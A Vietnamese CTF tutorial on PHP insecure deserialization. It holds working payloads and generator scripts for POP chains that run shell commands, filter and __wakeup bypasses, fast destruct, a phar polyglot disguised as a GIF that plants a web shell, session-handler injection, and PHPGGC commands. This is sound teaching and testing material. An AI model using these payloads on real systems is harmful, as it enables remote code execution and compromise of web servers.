# Insecure Deserialization với PHP

PHP object injection là dạng deserialization hay gặp nhất trong CTF web. Bài thường cho mã nguồn, có một chỗ gọi `unserialize()` với dữ liệu người dùng, và vài lớp có magic method để bạn xâu thành chuỗi.

> **Môi trường đã chạy thử:** PHP 7.4.33 (CLI) và PHP 8.3.37 (Apache, image `php:8.3-apache`). Mọi payload trong trang đều đã chạy trên cả hai bản, trừ chỗ ghi rõ khác biệt. PHPGGC chưa thử.

## Mục lục

- [Đọc hiểu chuỗi serialize](#đọc-hiểu-chuỗi-serialize)
- [Sửa dữ liệu, không cần gadget](#sửa-dữ-liệu-không-cần-gadget)
- [Magic method: nơi mã tự chạy](#magic-method-nơi-mã-tự-chạy)
- [Tự tạo payload](#tự-tạo-payload)
- [Chuỗi POP](#chuỗi-pop)
- [Tham chiếu R: vượt giá trị ngẫu nhiên](#tham-chiếu-r-vượt-giá-trị-ngẫu-nhiên)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Fast destruct](#fast-destruct)
- [Phar: unserialize không cần gọi unserialize()](#phar-unserialize-không-cần-gọi-unserialize)
- [Session dùng hai bộ tuần tự hoá khác nhau](#session-dùng-hai-bộ-tuần-tự-hoá-khác-nhau)
- [Gadget có sẵn trong thư viện: PHPGGC](#gadget-có-sẵn-trong-thư-viện-phpggc)
- [Tìm gadget trong mã nguồn](#tìm-gadget-trong-mã-nguồn)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Tham khảo](#tham-khảo)

## Đọc hiểu chuỗi serialize

| Viết | Nghĩa |
|---|---|
| `N;` | `null` |
| `b:1;` | `true` (`b:0;` là `false`) |
| `i:42;` | Số nguyên 42 |
| `d:1.5;` | Số thực |
| `s:5:"admin";` | Chuỗi dài **5 byte** |
| `S:5:"\61dmin";` | Chuỗi cho phép viết byte dạng `\xx` hệ 16, ở đây vẫn là `admin` |
| `a:2:{i:0;s:1:"x";s:3:"key";i:1;}` | Mảng 2 phần tử, lần lượt khoá rồi tới giá trị |
| `O:4:"User":2:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;}` | Đối tượng lớp `User` (tên dài 4), có 2 thuộc tính |
| `R:2;` | Tham chiếu tới giá trị thứ 2 |

Thuộc tính `protected` và `private` có tên đặc biệt khi serialize:

```text
protected $role     ->  s:7:"\0*\0role"
private $secret     ->  s:12:"\0Prot\0secret"      (Prot là tên lớp)
```

`\0` là byte null, nên khi chép từ trình duyệt hay Burp bạn sẽ thấy `%00*%00role`. Độ dài tính luôn các byte null. Tin vui: PHP 7.4 và 8.3 vẫn nhận tên **không có** phần `\0*\0`. Gửi `s:4:"role";s:5:"admin";` thì thuộc tính `protected $role` vẫn được gán thành `admin` (đã thử). Vậy khi tự viết payload, bạn khỏi phải lo chuyện byte null.

## Sửa dữ liệu, không cần gadget

Đổi giá trị: `s:5:"guest"` thành `s:5:"admin"`, `b:0` thành `b:1`, `i:2` (ID người dùng) thành `i:1`. Chuỗi đổi độ dài thì sửa luôn con số phía trước: `s:5:"admin"` thành `s:13:"administrator"`. Sai độ dài là `unserialize` trả về `false` ngay.

**Đổi kiểu dữ liệu để lách so sánh lỏng `==`.** Ứng dụng so token trong dữ liệu của bạn với token thật:

```php
$data = unserialize($_COOKIE['data']);
if ($data['token'] == $token_that) {
    // đăng nhập thành công
}
```

Bạn không biết token thật, nhưng có thể đổi kiểu của nó. Kết quả thử khi so với chuỗi `"chuoi-bi-mat"`:

| Giá trị bạn gửi | PHP 7.4 | PHP 8.3 |
|---|---|---|
| `s:8:"doan-bua";` | Sai | Sai |
| `i:0;` | **Đúng** | Sai |
| `b:1;` | **Đúng** | **Đúng** |

`b:1` chạy trên mọi phiên bản vì `true == "chuỗi không rỗng"` luôn đúng. `i:0` chỉ ăn trên PHP 7 và khi chuỗi bí mật không bắt đầu bằng chữ số. Ứng dụng dùng `===` thì cả hai đều thất bại.

## Magic method: nơi mã tự chạy

| Phương thức | Tự chạy khi nào |
|---|---|
| `__wakeup()`, `__unserialize()` | Ngay khi `unserialize` dựng xong đối tượng |
| `__destruct()` | Khi đối tượng bị huỷ, muộn nhất là lúc trang chạy xong |
| `__toString()` | Khi đối tượng bị dùng như chuỗi: `echo`, nối chuỗi bằng dấu `.`, so sánh với chuỗi, truyền vào hàm nhận chuỗi |
| `__call($ten, $doi_so)` | Khi gọi một phương thức không tồn tại |
| `__get($ten)` | Khi đọc một thuộc tính không tồn tại |
| `__set($ten, $gia_tri)` | Khi gán một thuộc tính không tồn tại |
| `__invoke()` | Khi đối tượng bị gọi như hàm: `$obj()` |

`__destruct` là điểm vào phổ biến nhất vì nó gần như luôn chạy, dù ứng dụng có dùng tới đối tượng hay không. Trường hợp nó không chạy, xem [Fast destruct](#fast-destruct).

## Tự tạo payload

Cách chắc ăn nhất là để chính PHP tạo payload. Khai báo các lớp **cùng tên, cùng thuộc tính** với lớp trên server (không cần chép phương thức), gán giá trị rồi gọi `serialize()`:

```php
<?php
class User {
    public $name;
    public $isAdmin;
}

$u = new User;
$u->name = "admin";
$u->isAdmin = true;

echo serialize($u), "\n";                    // để xem bằng mắt
echo base64_encode(serialize($u)), "\n";     // khi cookie là base64
echo urlencode(serialize($u)), "\n";         // khi đặt thẳng vào cookie hay URL
```

Kết quả: `O:4:"User":2:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;}` (đã thử).

- Lớp có namespace thì khai báo `namespace App\Models;` ở đầu tệp, hoặc sửa tay thành `O:15:"App\Models\User":...`.
- Khai báo mọi thuộc tính là `public` cho gọn, kể cả khi trên server chúng là `protected` hay `private`. Như mục trên đã nói, PHP 7.4 trở lên vẫn gán đúng.
- Máy không có PHP thì dùng Docker: `docker run --rm -v "$PWD:/w" -w /w php:8.3-cli php tao.php`.

## Chuỗi POP

Khi không có lớp nào chạy lệnh ngay trong `__destruct`, bạn phải nối nhiều lớp lại. Ví dụ mã nguồn có ba lớp:

```php
class Start {
    public $obj;
    function __destruct() { echo "Tam biet " . $this->obj; }        // nối chuỗi: gọi __toString của $obj
}
class Middle {
    public $helper;
    function __toString() { return $this->helper->run(); }        // gọi run(): $helper không có thì __call chạy
}
class End {
    public $cmd;
    function __call($ten, $doi_so) { return shell_exec($this->cmd); }
}
```

Chuỗi đi như sau: `Start::__destruct` nối chuỗi với `$obj`, nên `Middle::__toString` chạy. Nó gọi `run()` trên `$helper`, mà lớp `End` không có `run()`, nên `End::__call` chạy và gọi `shell_exec`. Tạo payload:

```php
<?php
class Start { public $obj; }
class Middle { public $helper; }
class End { public $cmd; }

$e = new End;    $e->cmd = "id";
$m = new Middle; $m->helper = $e;
$s = new Start;  $s->obj = $m;
echo serialize($s);
```

```text
O:5:"Start":1:{s:3:"obj";O:6:"Middle":1:{s:6:"helper";O:3:"End":1:{s:3:"cmd";s:2:"id";}}}
```

Server in ra `Tam biet uid=...`, chính là kết quả lệnh `id` (đã thử).

**Cách tìm chuỗi:** bắt đầu từ điểm vào (`__destruct`, `__wakeup`) và đi dần tới hàm nguy hiểm. Mỗi bước tự hỏi: thuộc tính nào mình điều khiển được, nó đang bị dùng như chuỗi, bị gọi phương thức, bị đọc thuộc tính hay bị gọi như hàm? Mỗi cách dùng đó lại mở ra một magic method trong bảng ở trên.

## Tham chiếu R: vượt giá trị ngẫu nhiên

Kiểu bài hay gặp: `__wakeup` gán một giá trị bí mật ngẫu nhiên, rồi kiểm tra bạn có đoán trúng không.

```php
class Guess {
    public $guess;
    public $secret;
    function __wakeup() { $this->secret = bin2hex(random_bytes(8)); }
    function check() { return $this->guess === $this->secret; }
}
```

Không ai đoán nổi 16 ký tự ngẫu nhiên. Nhưng bạn có thể biến `secret` thành **tham chiếu** tới `guess`, khi đó gán gì cho `secret` thì `guess` cũng đổi theo:

```text
O:5:"Guess":2:{s:5:"guess";N;s:6:"secret";R:2;}
```

`R:2` nghĩa là "trỏ tới giá trị thứ 2". Các giá trị được đánh số từ 1: số 1 là chính đối tượng `Guess`, số 2 là thuộc tính `guess`. Kết quả `check()` trả về đúng (đã thử). Muốn PHP tự tạo payload này thì viết `$g->secret = &$g->guess;` trước khi gọi `serialize($g)` (đã thử, ra đúng chuỗi trên).

## Vượt bộ lọc

| Bộ lọc | Cách vượt | Kết quả thử |
|---|---|---|
| `preg_match('/^O:\d+/', $data)`, chặn chuỗi bắt đầu bằng đối tượng | Bọc đối tượng trong mảng: `a:1:{i:0;O:6:"Logger":...}` | Chạy, `__destruct` vẫn được gọi |
| Chặn từ khoá trong dữ liệu, ví dụ `flag`, `system` | Đổi `s:` thành `S:` rồi viết ký tự dạng hệ 16: `S:4:"\66lag"` | Chạy, ra chuỗi `flag` |
| `preg_match('/O:\d+:/', $data)` | Mẹo cũ `O:+4:"User"` | **Không** chạy trên 7.4 và 8.3, chỉ còn tác dụng với PHP rất cũ |
| `__wakeup` xoá dữ liệu nguy hiểm | Khai số thuộc tính lớn hơn thực tế để `__wakeup` bị bỏ qua (CVE-2016-7124) | Chỉ PHP 5 trước 5.6.25 và PHP 7 trước 7.0.10, chưa thử |

Kiểm tra bằng `preg_match` mà không có dấu `^` thì gần như không có cách vượt trên PHP mới, hãy tìm đường khác như [phar](#phar-unserialize-không-cần-gọi-unserialize) hay [session](#session-dùng-hai-bộ-tuần-tự-hoá-khác-nhau).

## Fast destruct

Đôi khi ngay sau `unserialize`, ứng dụng làm một việc gây lỗi nghiêm trọng với đối tượng của bạn, ví dụ gọi một phương thức mà lớp gadget không có:

```php
$o = unserialize($_GET['data']);
$o->kiemTra();      // Logger không có kiemTra(): Fatal error
```

Trên PHP 7.4, lỗi này làm script dừng hẳn và **`__destruct` không bao giờ chạy** (đã thử). Mẹo "fast destruct" khiến đối tượng bị huỷ ngay trong lúc `unserialize`: đặt nó vào mảng, rồi ghi đè chính khoá đó bằng một giá trị khác.

```text
a:2:{i:0;O:6:"Logger":2:{s:4:"file";s:13:"/tmp/fast.txt";s:4:"data";s:2:"OK";}i:0;i:0;}
```

Khoá `0` xuất hiện hai lần, giá trị sau đè lên giá trị trước, đối tượng `Logger` mất tham chiếu cuối cùng nên bị huỷ ngay lập tức. Kết quả thử:

| | PHP 7.4 | PHP 8.3 |
|---|---|---|
| Payload thường, sau đó Fatal error | Không ghi tệp | Ghi được |
| Fast destruct, sau đó Fatal error | Ghi được | Ghi được |

Trên PHP 8.3, lỗi `Uncaught Error` kiểu này vẫn để PHP huỷ đối tượng đàng hoàng lúc kết thúc. Dù vậy cứ dùng fast destruct cho chắc khi không biết phiên bản.

## Phar: unserialize không cần gọi unserialize()

Tệp phar (một dạng tệp nén của PHP) có phần metadata lưu ở dạng serialize. Trên PHP 7, chỉ cần một hàm làm việc với tệp chạm vào đường dẫn `phar://...` là PHP đọc tệp phar và **unserialize metadata**, dù mã nguồn không có chữ `unserialize` nào. Điều kiện: tải được một tệp lên (đuôi gì cũng được), và điều khiển được đường dẫn đưa vào một hàm tệp.

Tạo tệp phar mang đối tượng gadget, đội lốt ảnh GIF:

```php
<?php
// Chạy: php -d phar.readonly=0 tao_phar.php
class Logger {                                      // lớp gadget giống trên server, chỉ cần thuộc tính
    public $file;
    public $data;
}

$l = new Logger;
$l->file = "/var/www/html/shell.php";
$l->data = '<?php system($_GET["c"]); ?>';

$p = new Phar("tao.phar");                          // lúc tạo, tên tệp phải có đuôi .phar
$p->startBuffering();
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>");   // đầu tệp giống ảnh GIF
$p->addFromString("a.txt", "a");
$p->setMetadata($l);                                 // đối tượng nằm trong metadata
$p->stopBuffering();
rename("tao.phar", "avatar.gif");
```

Tệp `avatar.gif` qua được `getimagesize()` với kiểu `image/gif` (đã thử). Tải nó lên, rồi tìm chỗ đưa được đường dẫn vào một hàm tệp, ví dụ chức năng kiểm tra ảnh có tồn tại không:

```text
?file=phar:///var/www/html/uploads/avatar.gif/a.txt
```

Kết quả thử trên PHP 7.4: mỗi hàm sau đều kích hoạt `__destruct` của đối tượng trong metadata (lúc script kết thúc): `file_exists`, `is_file`, `filesize`, `file_get_contents`, `md5_file`, `getimagesize`. Theo bài nghiên cứu gốc của Sam Thomas, hầu hết hàm làm việc với tệp đều bị, vì chúng cùng đi qua lớp stream wrapper của PHP.

**PHP 8 đã bỏ hành vi này.** Từ PHP 8.0, metadata chỉ được unserialize khi ứng dụng tự gọi `Phar::getMetadata()`. Kết quả thử trên PHP 8.3: không hàm nào ở trên kích hoạt nữa. Vậy trước khi dùng cách này, hãy chắc server chạy PHP 7 (xem header `X-Powered-By`, trang lỗi, hoặc [Nhận diện công nghệ](../00-Phuong-Phap/07-Nhan-Dien-Cong-Nghe.md)).

Tệp phar đội lốt ảnh còn dùng được để include mã PHP qua LFI trên mọi phiên bản, xem [Wrapper của PHP](../Path-Traversal-LFI/PHP-Wrappers.md#tệp-nén-với-phar-và-zip).

## Session dùng hai bộ tuần tự hoá khác nhau

PHP có nhiều cách lưu biến session, chọn bằng thiết lập `session.serialize_handler`:

| Bộ tuần tự hoá | `$_SESSION['name'] = 'guest'` được lưu thành |
|---|---|
| `php` (mặc định) | `name\|s:5:"guest";` |
| `php_serialize` | `a:1:{s:4:"name";s:5:"guest";}` |

Nếu một trang ghi session bằng `php_serialize`, còn trang khác đọc bằng `php`, thì dấu `|` trong dữ liệu bạn nhập sẽ bị hiểu nhầm là ranh giới giữa tên biến và giá trị. Ghi vào session một giá trị bắt đầu bằng `|`:

```text
|O:3:"Cmd":1:{s:3:"cmd";s:2:"id";}
```

Trang ghi lưu nó thành:

```text
a:1:{s:4:"name";s:34:"|O:3:"Cmd":1:{s:3:"cmd";s:2:"id";}";}
```

Trang đọc coi `a:1:{s:4:"name";s:34:"` là tên biến, phần sau dấu `|` là giá trị, và dựng một đối tượng `Cmd`. Kết quả thử trên PHP 8.3: `__destruct` của `Cmd` chạy, in ra `uid=33(www-data)`, kèm cảnh báo `Failed to decode session object. Session has been destroyed`. Cảnh báo này đến sau khi đối tượng đã được dựng nên không ảnh hưởng gì.

Dấu hiệu nhận biết: mã nguồn có `ini_set('session.serialize_handler', ...)` ở một số trang mà không phải mọi trang.

## Gadget có sẵn trong thư viện: PHPGGC

Phần này **chưa thử**. PHPGGC là bộ sưu tập chuỗi gadget cho các framework và thư viện PHP phổ biến (Laravel, Symfony, Monolog, Guzzle, WordPress...), chạy offline trên máy bạn để in ra payload.

```bash
git clone https://github.com/ambionics/phpggc
cd phpggc
./phpggc -l                              # liệt kê mọi chuỗi gadget
./phpggc -l laravel                      # lọc theo tên
./phpggc -i Monolog/RCE1                 # xem phiên bản bị ảnh hưởng và đối số cần truyền
./phpggc Monolog/RCE1 system id          # in payload
./phpggc -b Monolog/RCE1 system id       # mã hoá base64
./phpggc -u Monolog/RCE1 system id       # mã hoá URL
./phpggc -f Monolog/RCE1 system id       # bọc kiểu fast destruct
./phpggc -a Monolog/RCE1 system id       # viết chuỗi bằng S: và mã hệ 16
./phpggc -p phar -o x.phar Monolog/RCE1 system id     # đóng vào tệp phar
```

Chọn chuỗi theo thư viện và **phiên bản**: đọc `composer.json`, `composer.lock` hay thư mục `vendor/` (qua LFI hoặc mã nguồn được cho), rồi đối chiếu với cột phiên bản trong `./phpggc -l`.

## Tìm gadget trong mã nguồn

```bash
grep -rn "function __destruct\|function __wakeup\|function __toString\|function __call\|function __get\|function __invoke" --include=*.php .
grep -rn "unserialize(\|serialize_handler\|phar://" --include=*.php .
```

Với mỗi magic method tìm được, xem nó làm gì với các thuộc tính: gọi hàm nào, ghép chuỗi ở đâu, include tệp gì. Một lớp ghi tệp, include tệp hay gọi `call_user_func($this->a, $this->b)` là gadget quý.

## Khi không thấy kết quả

- **`unserialize` trả về `false` và không báo gì** (PHP 7 ẩn Notice): sai độ dài chuỗi, thiếu `;` hoặc `}`. Đếm lại độ dài theo **byte**, chữ có dấu tiếng Việt chiếm 2 đến 3 byte mỗi chữ.
- **Đối tượng thành `__PHP_Incomplete_Class`:** sai tên lớp, thiếu namespace, hoặc lớp chưa được nạp. Ứng dụng gọi `unserialize($data, ['allowed_classes' => false])` thì mọi đối tượng đều thành lớp này (đã thử), lúc đó chỉ còn cách sửa dữ liệu dạng mảng và giá trị.
- **Byte null bị mất khi chép dán:** bỏ hẳn phần `\0*\0` (PHP 7.4 trở lên vẫn nhận), hoặc mã hoá URL thành `%00`.
- **`__destruct` không chạy:** có lỗi nghiêm trọng xảy ra sau `unserialize`, dùng [fast destruct](#fast-destruct).
- **phar không kích hoạt gì:** server chạy PHP 8.
- **Thuộc tính lạ bị thêm vào:** PHP 8.2 trở lên báo `Deprecated: Creation of dynamic property` nhưng vẫn gán (đã thử). Kiểm tra lại tên thuộc tính.

## Tham khảo

- [PayloadsAllTheThings: PHP Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/PHP.md)
- [PHPGGC](https://github.com/ambionics/phpggc)
- [PHP RFC: Don't automatically unserialize Phar metadata outside getMetadata()](https://wiki.php.net/rfc/phar_stop_autoloading_metadata)
- [PortSwigger: Exploiting insecure deserialization vulnerabilities](https://portswigger.net/web-security/deserialization/exploiting)
